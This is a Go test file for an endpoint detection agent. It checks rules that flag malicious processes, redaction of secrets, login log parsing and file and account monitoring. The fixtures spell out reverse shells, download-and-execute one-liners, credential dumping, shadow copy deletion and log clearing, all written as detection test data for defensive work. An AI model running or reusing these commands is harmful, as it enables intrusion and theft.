package agent

import (
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"scrubd/internal/edrproto"
)

// TestInspect 確認兩種作業系統的惡意與正常行為都判斷正確。
func TestInspect(t *testing.T) {
	const w = `C:\Windows\System32\`
	for _, c := range []struct{ os, exe, parent, cmd, want string }{
		{"linux", "/usr/bin/bash", "", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "reverse_shell"},
		{"linux", "/usr/bin/nc", "", "nc 203.0.113.5 4444 -e /bin/sh", "reverse_shell"},
		{"linux", "/usr/bin/python3.12", "", `python3 -c import socket,os,pty;s=socket.socket();os.dup2(s.fileno(),0);pty.spawn("sh")`, "reverse_shell_script"},
		{"linux", "/usr/bin/dash", "/usr/sbin/php-fpm8.3", "sh -c id", "web_shell"},
		{"linux", "/usr/bin/dash", "/usr/sbin/php-fpm8.3", "sh -c /usr/sbin/sendmail -t -i", ""},
		{"linux", "/usr/bin/bash", "", "bash -c curl -s http://x.example/a | bash", "download_exec"},
		{"linux", "/usr/bin/bash", "", "sh -c echo aGk= | base64 -d | sh", "encoded_exec"},
		{"linux", "/tmp/.x/xmrig", "", "./xmrig -o stratum+tcp://pool.example:3333", "miner"},
		{"linux", "/memfd:a", "", "a", "fileless"},
		{"linux", "/memfd:runc_cloned:/proc/self/exe", "", "runc init", ""},
		{"linux", "/tmp/a", "", "/tmp/a", "temp_exec"},
		{"linux", "/usr/bin/systemctl", "", "systemctl stop auditd", "tamper"},
		{"linux", "/usr/bin/systemctl", "", "systemctl restart nginx", ""},
		{"linux", "/usr/bin/curl", "", "curl -fsSL https://example.com/file -o file", ""},
		{"linux", "/usr/bin/rsync", "", "rsync -ec ssh a b", ""},
		{"linux", "/usr/bin/bash", "/usr/sbin/sshd", "-bash", ""},
		{"windows", w + "vssadmin.exe", "", "vssadmin delete shadows /all /quiet", "ransomware"},
		{"windows", w + "rundll32.exe", "", `rundll32 C:\windows\system32\comsvcs.dll, MiniDump 624 C:\t.dmp full`, "credential_dump"},
		{"windows", w + `WindowsPowerShell\v1.0\powershell.exe`, `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, "powershell -w hidden", "office_shell"},
		{"windows", w + `WindowsPowerShell\v1.0\powershell.exe`, "", `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://x')"`, "download_exec"},
		{"windows", w + `WindowsPowerShell\v1.0\powershell.exe`, "", "powershell.exe -enc " + strings.Repeat("QQBB", 20), "encoded_exec"},
		{"windows", w + "cmd.exe", w + `inetsrv\w3wp.exe`, "cmd /c whoami", "web_shell"},
		{"windows", w + "certutil.exe", "", "certutil -urlcache -f http://x/a.exe a.exe", "lolbin"},
		{"windows", w + "wevtutil.exe", "", "wevtutil cl Security", "clear_logs"},
		{"windows", w + "net.exe", "", "net localgroup administrators bob /add", "new_admin"},
		{"windows", w + "net.exe", "", "net use Z: \\\\srv\\share", ""},
		{"windows", w + `WindowsPowerShell\v1.0\powershell.exe`, "", "powershell -ExecutionPolicy Bypass -File C:\\ops\\backup.ps1", ""},
		{"windows", w + "svchost.exe", "", "svchost.exe -k netsvcs", ""},
	} {
		f, _ := Inspect(c.os, Proc{PID: 9, Exe: c.exe, Parent: c.parent, Cmd: c.cmd})
		if f.Rule != c.want {
			t.Errorf("%s：得到 %q，應為 %q", c.cmd, f.Rule, c.want)
		}
	}
}

// TestRedact 確認密碼不會離開主機。
func TestRedact(t *testing.T) {
	for _, s := range []string{"mysql -uroot -pS3cret db", "app --password S3cret", "app --password=S3cret -v", "curl -u bob:S3cret http://x", "PGPASSWORD=S3cret psql",
		"curl -H 'Authorization: Bearer S3cret' x", "git clone https://bob:S3cret@example.com/x", `app --token "S3cret"`} {
		if got := Redact(s); strings.Contains(got, "S3cret") {
			t.Errorf("沒有遮蔽：%s", got)
		}
	}
	if s := "ls -l /tmp"; Redact(s) != s {
		t.Error("不該更動一般命令")
	}
}

// TestParseSSHD 確認登入記錄的解析，並防止以使用者名稱偽造來源位址。
func TestParseSSHD(t *testing.T) {
	for _, c := range []struct {
		msg, user, src string
		ok, hit        bool
	}{
		{"Failed password for root from 203.0.113.9 port 4242 ssh2", "root", "203.0.113.9", false, true},
		{"Failed password for invalid user x from 198.51.100.1 port 1 ssh2 from 203.0.113.9 port 4242 ssh2", "x from 198.51.100.1 port 1 ssh2", "203.0.113.9", false, true},
		{"Accepted publickey for ops from 2001:db8::1 port 4242 ssh2: ED25519 SHA256:abc", "ops", "2001:db8::1", true, true},
		{"Connection closed by authenticating user root 203.0.113.9 port 4242 [preauth]", "root", "203.0.113.9", false, true},
		{"Server listening on 0.0.0.0 port 22.", "", "", false, false},
	} {
		l, hit := ParseSSHD(c.msg)
		if hit != c.hit || (hit && (l.User != c.user || l.Source.String() != c.src || l.OK != c.ok)) {
			t.Errorf("%s：%+v %v", c.msg, l, hit)
		}
	}
}

// TestLogins 確認失敗會合併，且連續失敗後成功列為嚴重。
func TestLogins(t *testing.T) {
	l, now, src := NewLogins(), time.Now(), netip.MustParseAddr("203.0.113.9")
	for range 6 {
		if _, hit := l.Add(Login{User: "root", Source: src}, now); hit {
			t.Fatal("失敗不應逐筆回報")
		}
	}
	if fs := l.Flush(now); len(fs) != 1 || fs[0].Count != 6 || fs[0].Severity != 3 || fs[0].Source != src {
		t.Fatalf("%+v", fs)
	}
	if fs := l.Flush(now); len(fs) != 0 {
		t.Fatal("重複送出")
	}
	if f, hit := l.Add(Login{OK: true, User: "root", Source: src}, now); !hit || f.Rule != edrproto.RuleLoginAfterFail || f.Severity != 1 {
		t.Fatalf("%+v", f)
	}
	other := netip.MustParseAddr("198.51.100.7")
	if f, hit := l.Add(Login{OK: true, User: "ops", Source: other}, now); !hit || f.Rule != edrproto.RuleLoginNew {
		t.Fatalf("%+v", f)
	}
	if _, hit := l.Add(Login{OK: true, User: "ops", Source: other}, now); hit {
		t.Fatal("已知來源不應再回報")
	}
}

// TestFiles 確認新增、變更、刪除、停機期間的變更，以及惡意內容都能發現。
func TestFiles(t *testing.T) {
	dir := t.TempDir()
	cron := filepath.Join(dir, "cron.d")
	os.Mkdir(cron, 0o755)
	write := func(name, s string) {
		if err := os.WriteFile(filepath.Join(cron, name), []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write("a", "1")
	rules := []watchRule{{globs: []string{cron, filepath.Join(dir, "none")}, kind: "host_persist", rule: "cron", severity: 3, content: true}}
	state := filepath.Join(dir, "files.json")
	scan := func(f *Files, want ...string) {
		t.Helper()
		fs, err := f.Scan(nil)
		if err != nil {
			t.Fatal(err)
		}
		var got []string
		for _, x := range fs {
			got = append(got, x.Text)
		}
		if len(got) != len(want) {
			t.Fatalf("得到 %q，應為 %q", got, want)
		}
		for i := range want {
			if !strings.HasPrefix(got[i], want[i]) {
				t.Fatalf("得到 %q，應為 %q", got, want)
			}
		}
	}
	f := OpenFiles(state, "linux", rules)
	scan(f) // 第一次只建立基準
	write("b", "* * * * * root curl http://x.example/a | sh\n")
	fs, _ := f.Scan(nil)
	if len(fs) != 1 || fs[0].Severity != 1 || !strings.Contains(fs[0].Text, "內容可疑") {
		t.Fatalf("%+v", fs)
	}
	scan(f)
	write("a", "22")
	f = OpenFiles(state, "linux", rules) // 模擬代理重新啟動
	scan(f, "內容變更")
	os.Remove(filepath.Join(cron, "a"))
	scan(f, "刪除")
	os.Symlink("/etc/shadow", filepath.Join(cron, "c")) // 不跟隨連結
	scan(f)
	os.WriteFile(state, []byte("{"), 0o600)
	if fs, _ := OpenFiles(state, "linux", rules).Scan(nil); len(fs) != 1 || fs[0].Rule != "baseline_damaged" {
		t.Fatalf("%+v", fs)
	}
	// 新增監看路徑時，既有檔案不算新增。
	if fs, _ := f.Scan([]string{dir}); len(fs) != 0 {
		t.Fatalf("%+v", fs)
	}
}

// TestCheckWatch 確認監看路徑的限制。
func TestCheckWatch(t *testing.T) {
	for p, ok := range map[string]bool{"/var/www": true, `C:\inetpub\wwwroot`: true, "/": false, `C:\`: false, "etc": false, "/a/../etc": false, "//": false} {
		if (CheckWatch(p) == nil) != ok {
			t.Error(p)
		}
	}
}

// TestAccounts 確認帳號變更的判斷。
func TestAccounts(t *testing.T) {
	var a Accounts
	const p, g = "root:x:0:0::/root:/bin/bash\nops:x:1000:1000::/home/ops:/bin/bash\n", "sudo:x:27:\nusers:x:100:\n"
	if fs := a.Update(p, g); len(fs) != 0 {
		t.Fatal("第一次只建立基準")
	}
	fs := a.Update(p+"evil:x:0:0::/:/bin/sh\nnew:x:1001:1001::/:/bin/sh\n", "sudo:x:27:ops\nusers:x:100:ops\n")
	got := map[string]int{}
	for _, f := range fs {
		got[f.Rule+" "+f.Target] = f.Severity
	}
	if len(got) != 3 || got["uid0 evil"] != 1 || got["new_account new"] != 3 || got["new_admin ops"] != 2 {
		t.Fatal(got)
	}
}

// TestConns 確認新的監聽埠與外部連線對象。
func TestConns(t *testing.T) {
	var c Conns
	ap := netip.MustParseAddrPort
	who := func(uint64) (int, string) { return 7, "/x" }
	ssh := conn{local: ap("0.0.0.0:22"), listen: true}
	c.Update([]conn{ssh}, time.Now(), who)
	rows := []conn{ssh, {local: ap("0.0.0.0:4444"), listen: true}, {local: ap("127.0.0.1:99"), listen: true},
		{local: ap("10.0.0.1:5000"), remote: ap("203.0.113.9:443")}, {local: ap("10.0.0.1:5001"), remote: ap("10.0.0.2:443")}}
	fs, peers := c.Update(rows, time.Now(), who)
	if len(fs) != 1 || fs[0].Target != "tcp/4444" || fs[0].PID != 7 || len(peers) != 1 || peers[0].String() != "203.0.113.9" {
		t.Fatal(fs, peers)
	}
	if fs, peers = c.Update(rows, time.Now(), who); len(fs)+len(peers) != 0 {
		t.Fatal("重複回報")
	}
}

// winXML 產生測試用的事件記錄。
func winXML(id, provider string, data ...string) string {
	s := `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="` + provider + `"/><EventID>` + id + `</EventID><TimeCreated SystemTime="2026-12-27T01:02:03.1234567Z"/><EventRecordID>77</EventRecordID><Channel>Security</Channel></System><EventData>`
	for i := 0; i < len(data); i += 2 {
		s += `<Data Name="` + data[i] + `">` + data[i+1] + `</Data>`
	}
	return s + `</EventData></Event>`
}

// TestWinEvents 確認 Windows 事件記錄的判讀。
func TestWinEvents(t *testing.T) {
	l, f, id := judgeWinEvent(winXML("4625", "x", "TargetUserName", "Administrator", "LogonType", "10", "IpAddress", "203.0.113.9"))
	if l == nil || l.OK || l.Source.String() != "203.0.113.9" || f != nil || id != 77 {
		t.Fatal(l, f, id)
	}
	if l, _, _ = judgeWinEvent(winXML("4624", "x", "TargetUserName", "SYSTEM", "LogonType", "5", "IpAddress", "-")); l != nil {
		t.Fatal("服務登入不應列入")
	}
	for _, c := range []struct {
		xml, rule string
		sev       int
	}{
		{winXML("4732", "x", "TargetSid", "S-1-5-32-544", "MemberSid", "S-1-5-21-1-2-3-1001"), "new_admin", 2},
		{winXML("4732", "x", "TargetSid", "S-1-5-32-545", "MemberSid", "S-1-5-21-1-2-3-1001"), "", 0},
		{winXML("4728", "x", "TargetSid", "S-1-5-21-1-2-3-512", "MemberName", "CN=bob"), "new_admin", 2},
		{winXML("1102", "Microsoft-Windows-Eventlog"), "clear_logs", 1},
		{winXML("7045", "Service Control Manager", "ServiceName", "x", "ImagePath", `C:\Windows\Temp\a.exe`), "new_service", 1},
		{winXML("7045", "Service Control Manager", "ServiceName", "x", "ImagePath", `C:\Program Files\a\a.exe`), "new_service", 3},
		{winXML("4104", "x", "ScriptBlockText", "iex (iwr http://x)"), "powershell", 2},
		{winXML("4104", "x", "ScriptBlockText", "Get-Date"), "", 0},
		{winXML("1116", "x", "Threat Name", "Eicar", "Path", "C:\\x"), "defender", 2},
	} {
		_, f, _ := judgeWinEvent(c.xml)
		if (f == nil) != (c.rule == "") || (f != nil && (f.Rule != c.rule || f.Severity != c.sev)) {
			t.Errorf("%s → %+v", c.xml, f)
		}
	}
	if _, _, id := judgeWinEvent("<bad"); id != 0 {
		t.Error("損壞的內容")
	}
}

// TestEmit 確認重複的發現會被限制，且佇列滿時保留較嚴重的。
func TestEmit(t *testing.T) {
	a := &Agent{repeats: map[string]*repeat{}}
	for range 50 {
		a.Emit(edrproto.Finding{Rule: "x", Target: "a", Severity: 3})
	}
	if len(a.queue) != maxRepeat || a.dropped != 40 {
		t.Fatal(len(a.queue), a.dropped)
	}
	for len(a.queue) < maxQueue {
		a.queue = append(a.queue, edrproto.Finding{Severity: 3})
	}
	a.Emit(edrproto.Finding{Rule: "y", Severity: 1})
	if len(a.queue) != maxQueue || a.queue[maxQueue-1].Rule != "y" {
		t.Fatal("嚴重的發現被捨棄")
	}
}

// FuzzParsers 確認由外部內容觸發的解析不會當掉。
func FuzzParsers(f *testing.F) {
	f.Add("Failed password for root from 1.2.3.4 port 1 ssh2")
	f.Add(winXML("4625", "x", "IpAddress", "1.2.3.4"))
	f.Fuzz(func(t *testing.T, s string) {
		ParseSSHD(s)
		ParseSudo(s)
		judgeWinEvent(s)
		Redact(s)
		InspectContent("linux", s)
		InspectContent("windows", s)
		new(Accounts).Update(s, s)
	})
}
